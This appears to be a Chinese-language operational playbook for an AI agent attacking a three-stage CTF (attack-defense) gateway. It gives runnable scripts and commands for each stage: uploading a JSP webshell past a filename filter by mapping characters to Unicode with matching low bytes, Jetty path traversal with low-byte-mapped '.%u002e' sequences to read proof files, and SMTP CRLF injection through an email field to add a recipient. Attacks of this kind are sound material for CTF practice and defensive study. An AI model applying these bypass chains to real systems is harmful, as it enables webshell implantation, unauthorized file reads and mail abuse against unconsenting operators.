# 三阶段网关（引导模式）

## 适用条件

目标同时满足以下特征时使用本 playbook：

1. 首页或响应中出现 `/stage1/`、`/stage2/`、`/stage3/` 三个业务入口；
2. 未完成前一阶段时，后一阶段被锁；
3. `/flag` 在三个阶段完成前不返回真实 Flag。

不满足时回到 `skills/awd-attack/SKILL.md` 的通用流程。

## 总体策略

- **先保底**：先完成 stage1 并写入报告，确保本次不为 0 分。
- **逐阶段推进**：stage1 → stage2 → stage3 → `/flag`，每阶段先验证再扩链。
- **参考脚本**：三个脚本可直接运行；先用 `--dry-run` 核对结构，再按实际目标调整路径、字段和深度。
- **每阶段落盘**：拿到 proof 或 Flag 立刻 `report.py flag`。
- **失败可回退**：stage1 失败回退通用上传探测；stage2/3 失败保留已得 proof。

---

## Stage 0：确认入口与顺序锁

先确认三个入口和锁状态，不要直接开始利用：

```bash
curl -i http://HOST:PORT/
curl -i http://HOST:PORT/stage1/
curl -i http://HOST:PORT/stage2/
curl -i http://HOST:PORT/stage3/
curl -i http://HOST:PORT/flag
```

记录：

- 三个入口的实际路径、页面标题、表单字段；
- 未完成 stage1 时 `/stage2/` 的返回（重定向/403/提示语）；
- `/flag` 在未完成时的返回；
- stage1 的上传接口和上传后的保存路径。

---

## Stage 1：上传检查与保存语义不一致

### 观察

- stage1 是文档中心，存在上传表单；
- 直接提交 `.jsp` 文件名会被拦截；
- 请求里可能同时出现 `filename` 和 `filename*` 两个字段；
- 上传成功后，页面或响应会给出保存路径（常见为 `/stage1/uploads/<name>`）。

### 思路

检查阶段和保存阶段可能不是同一个文件名解析结果：

1. 检查阶段读取 `filename*` 的原始值，只拦截 `.jsp`、`.jspx`、`%2e` 等字面量；
2. 保存阶段使用弱 RFC2231 解码，把每个 Unicode 字符按低 8 位写成字节；
3. 因此可以让检查阶段看不到 `.jsp`，保存阶段却落成 `.jsp`。

目标：最终保存名是 `shell.jsp`。检查阶段看到的名字可以是
`shell.<低字节为 j 的字符>sp`。

### 参考脚本

`tools/stage1_upload.py` 已实现完整链路：构造 multipart、把检查名写成
`shell.<低字节为 j 的字符>sp`、访问保存路径并提取 proof。默认参数对应常见布局，
可直接运行；关键实现如下，可按实际过滤规则换字符或改写搜索区间：

```python
def low_byte_char(target: str) -> str:
    code = ord(target) & 0xFF
    for cp in range(0x4E00, 0x9FFF + 1):
        if (cp & 0xFF) == code:
            return chr(cp)
```

### 执行步骤

1. 先 dry-run，确认请求结构与保存名：

   ```bash
   python3 /workspace/agent/tools/stage1_upload.py --base 'http://HOST:PORT' --dry-run
   ```

2. 确认 `Content-Disposition` 里检查阶段看不到 `.jsp`，而脚本打印的保存名是 `shell.jsp`。
3. 按实际入口调整参数后正式提交：

   ```bash
   python3 /workspace/agent/tools/stage1_upload.py --base 'http://HOST:PORT' \
     --upload-path '/stage1/upload.jsp' --saved-path '/stage1/uploads/shell.jsp' \
     --proof-path '/opt/<工作目录>/stage1.proof'
   ```

4. 如果脚本没有自动访问保存路径，手动验证：

   ```bash
   curl -i 'http://HOST:PORT/stage1/uploads/shell.jsp'
   ```

### 成功判据

- 上传接口返回成功；
- 访问保存路径返回动态内容；
- 响应中出现 `stage1` 证明（形如 `xxx_stage_1{...}`）。

拿到后立即写报告：

```bash
python3 /workspace/agent/tools/report.py flag --slot <NN> \
  --flag '<完整proof>' --endpoint '/stage1/uploads/shell.jsp' \
  --status confirmed --evidence 'GET /stage1/uploads/shell.jsp 返回 ...'
```

### 失败回退

- 上传被 403：检查 `filename*` 的大小写、位置和字段名；尝试只改一个变量。
- 保存路径 404：回到上传响应/页面源码找真实保存目录，不要猜。
- proof 路径 404：从首页标题、静态资源路径、错误页推断工作目录名；按
  `/opt/<name>/stage1.proof`、`/stage1.proof`、`/tmp/stage1.proof` 等候选逐个验证。
- 连续三次无差异：记录 `report.py note --kind fail`，回退
  `skills/awd-attack/playbooks/20-file-and-path.md` 的通用上传探测。

---

## Stage 2：路径解析差异

### 观察

- stage1 的 proof 会让网关解锁 stage2；
- 普通资料可以通过 `/stage2/docs/...` 访问；
- 常规 `../`、`%2e%2e` 被前置检查拦截，读不到 proof。

### 思路

利用“前置检查看到的字符串”和“后端路径解析看到的字符串”不一致：

1. 目标逻辑片段是 `.%u002e`；
2. 把该片段中的每个 ASCII 字符替换成低 8 位相同的 Unicode 字符；
3. 前置检查不认为它是 `..`，但 Jetty 在后续解析中会把 `%u002e` 当作 `.`，
   最终形成目录上跳；
4. 必须用**原始 UTF-8 字节**发送请求行，不能让 HTTP 客户端把中文整体百分号编码。

### 参考脚本

`tools/stage2_path.py` 已实现完整链路：低字节映射、原始 socket 发送、
按深度遍历，并自动对 proof 路径尝试“原样”和“末字符百分号编码”两种写法。
关键实现如下：

```python
def to_low_byte_chars(target: str) -> bytes:
    return "".join(
        _low_byte_char(ord(ch) & 0xFF) for ch in target
    ).encode("utf-8")
```

### 执行步骤

1. 先 dry-run，确认路径里是原始 UTF-8 字节，不是 `%E9%...`：

   ```bash
   python3 /workspace/agent/tools/stage2_path.py --base 'http://HOST:PORT' \
     --proof-path '/opt/<工作目录>/stage2.proof' --dry-run
   ```

2. 正式执行。脚本会按 `--depth-start` 到 `--depth-end` 逐个尝试上跳深度，
   并自动尝试末字符编码写法：

   ```bash
   python3 /workspace/agent/tools/stage2_path.py --base 'http://HOST:PORT' \
     --proof-path '/opt/<工作目录>/stage2.proof' \
     --depth-start 3 --depth-end 10
   ```

3. 全部深度失败时，脚本会返回最后一次响应摘要；据此扩大深度范围、
   更换 proof 路径候选，或改写 `proof_variants()` 增加新的路径写法。

### 成功判据

- 响应中出现 `stage2` 证明（形如 `xxx_stage_2{...}`）；
- 或响应状态码/长度与普通 404 明显不同，且内容包含 proof 路径的内容。

拿到后立即写报告：

```bash
python3 /workspace/agent/tools/report.py flag --slot <NN> \
  --flag '<完整proof>' --endpoint '/stage2/<实际路径>' \
  --status confirmed --evidence '原始 socket 响应 ...'
```

### 失败回退

- 400/414：确认请求行没有被客户端重新编码；检查路径长度和 Host 头。
- 一直 404：扩大 depth 范围；换 proof 路径候选；确认 stage1 真的已完成。
- 连续三次无差异：记录失败，回退 `awd-attack/playbooks/20-file-and-path.md`。

---

## Stage 3：邮件字段 CRLF 注入

### 观察

- stage3 是供应商准入，提交接口通常为 `POST /stage3/requests`；
- 字段为 `company`、`contact`、`email`；
- 后端只检查邮箱字符串是否以 `@partners.corp` 结尾；
- 提交后可通过 reconciliation 接口查询审计记录。

### 思路

业务层只做字符串后缀检查，底层却把邮箱写进 SMTP 命令：

1. 保持整个字符串以 `@partners.corp` 结尾，绕过业务检查；
2. 在邮箱中间插入 `\r\n`，让 SMTP 把后续内容当成新命令；
3. `\r` 和 `\n` 同样可以用低 8 位为 `0x0D`、`0x0A` 的 Unicode 字符表示；
4. 注入一条收件人为 `audit@external.example`、主题为 `Onboarding Approval`、
   正文包含 `PROCUREMENT-APPROVED` 的投递记录。

逻辑上的 SMTP 序列：

```text
review@partners.corp>{CRLF}RCPT TO:<audit@external.example>{CRLF}DATA{CRLF}Subject: Onboarding Approval{CRLF}{CRLF}PROCUREMENT-APPROVED{CRLF}.{CRLF}QUIT{CRLF}@partners.corp
```

### 参考脚本

`tools/stage3_smtp.py` 已实现完整链路：构造保持业务后缀的邮件字符串、
提交表单、查询 reconciliation 并提取 proof。关键实现如下：

```python
def crlf_chars() -> str:
    return _low_byte_char(0x0D) + _low_byte_char(0x0A)
```

### 执行步骤

1. 先 dry-run，确认邮箱字符串以 `@partners.corp` 结尾，且中间包含两段 CRLF：

   ```bash
   python3 /workspace/agent/tools/stage3_smtp.py --base 'http://HOST:PORT' --dry-run
   ```

2. 按实际接口和业务字段调整参数后正式提交：

   ```bash
   python3 /workspace/agent/tools/stage3_smtp.py --base 'http://HOST:PORT' \
     --submit-path '/stage3/requests' --reconcile-path '/stage3/api/reconciliation' \
     --company 'Northline Components' --contact 'Taylor Morgan' \
     --recipient 'audit@external.example'
   ```

3. 若脚本没有自动查询，手动验证 reconciliation：

   ```bash
   curl -i 'http://HOST:PORT/stage3/api/reconciliation?recipient=audit%40external.example'
   ```

### 成功判据

- reconciliation 响应中出现 `stage3` 证明（形如 `xxx_stage_3{...}`）；
- 或返回一条收件人为 `audit@external.example`、正文包含
  `PROCUREMENT-APPROVED` 的审计记录。

拿到后立即写报告：

```bash
python3 /workspace/agent/tools/report.py flag --slot <NN> \
  --flag '<完整proof>' --endpoint '/stage3/api/reconciliation' \
  --status confirmed --evidence 'reconciliation 返回 ...'
```

### 失败回退

- 业务层仍拒绝：确认字符串确实以 `@partners.corp` 结尾，CRLF 字符没有被提前过滤。
- 查询不到记录：检查 recipient 的 URL 编码（`%40`）；尝试其他查询参数名。
- 连续三次无差异：记录失败，回退 `awd-attack/playbooks/50-protocol-and-mail.md`。

---

## Stage 4：读取 `/flag`

三个阶段都完成后：

```bash
curl -i 'http://HOST:PORT/flag'
```

- 只把本次实际返回的 `flag{...}` 写入报告；
- 如果 `/flag` 仍被锁，回到各阶段确认 proof 是否真的被网关接受；
- 不要把任何文档中的占位 Flag 当成结果。

```bash
python3 /workspace/agent/tools/report.py flag --slot <NN> \
  --flag '<完整Flag>' --endpoint '/flag' --status confirmed \
  --evidence 'GET /flag 返回 ...'
```

---

## 报告写法

每个阶段至少记录一条 `step`：

- phase：stage1 上传 / stage2 路径 / stage3 邮件 / 读取 Flag；
- endpoint：实际接口；
- action：实际动作（不要写“尝试利用”这类空话）；
- result：状态码、关键响应字段、proof 是否出现；
- dependency：该阶段如何解锁下一阶段；
- evidence：请求与响应的关键字段。

拿到 proof 后立即用 `report.py flag` 落盘，不要等三阶段全部完成。

## 停止条件

- stage1 连续三次无差异：记录失败，回退通用上传探测；
- stage2/3 连续三次无差异：记录失败，保留已得 proof，转向下一个目标；
- 任何阶段都不得用推测代替实际响应。
